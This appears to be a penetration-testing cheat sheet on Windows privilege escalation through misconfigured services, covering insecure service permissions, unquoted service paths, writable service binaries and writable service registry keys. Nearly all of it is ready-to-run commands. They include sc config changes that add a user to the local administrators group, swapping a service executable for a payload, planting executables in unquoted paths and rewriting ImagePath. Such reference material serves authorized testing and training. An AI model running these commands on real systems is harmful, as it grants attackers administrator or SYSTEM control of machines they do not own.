---
title: Service misconfigurations
description: Insecure service permissions, unquoted service paths, writable service binaries, and writable service registry keys.
status: unverified
origin: privilege-escalation/windows-privesc.md §4, §12
related:
  - windows-privilege-escalation/registry-and-tasks
  - windows-privilege-escalation/dll-hijacking
---

```text
# Enumerate services + their binary paths
PS> Get-CimInstance win32_service | Select Name,StartName,State,PathName
C:\> sc query; sc qc SERVICE_NAME
C:\> wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows"
```

## Insecure service permissions (you can reconfigure it)

```cmd
C:\> accesschk.exe /accepteula -uwcqv "Authenticated Users" *
C:\> accesschk.exe /accepteula -uwcqv %USERNAME% *
# If you have SERVICE_CHANGE_CONFIG / WRITE_DAC:
sc config SERVICE_NAME binpath= "cmd /c net localgroup administrators USER /add"
sc config SERVICE_NAME obj= LocalSystem start= auto
net stop SERVICE_NAME && net start SERVICE_NAME
# PowerUp: Invoke-ServiceAbuse -Name SERVICE_NAME -UserName domain\user
```

## Unquoted service path

```cmd
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows" | findstr /i /v """
# e.g. path = C:\Program Files\Some App\svc.exe  (unquoted, space)
# drop malicious: C:\Program.exe  or  C:\Program Files\Some.exe  (need write to that dir)
```

### Unquoted service path (worked)

```cmd
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows" | findstr /i /v """
:: path = C:\Program Files\Vuln App\svc.exe  -> if you can write C:\Program Files\Vuln\
:: drop Vuln.exe (or Program.exe at C:\) and restart the service.
```

## Weak file/folder perms on the service binary (overwrite it)

```cmd
accesschk.exe /accepteula -quvw "C:\Path\To\service.exe"
# If writable: replace exe with payload, restart service.
```

## Writable service registry

```cmd
accesschk.exe /accepteula -kvuqsw "Authenticated Users" HKLM\System\CurrentControlSet\Services
reg add HKLM\SYSTEM\CurrentControlSet\Services\SVC /v ImagePath /t REG_EXPAND_SZ /d "payload" /f
```
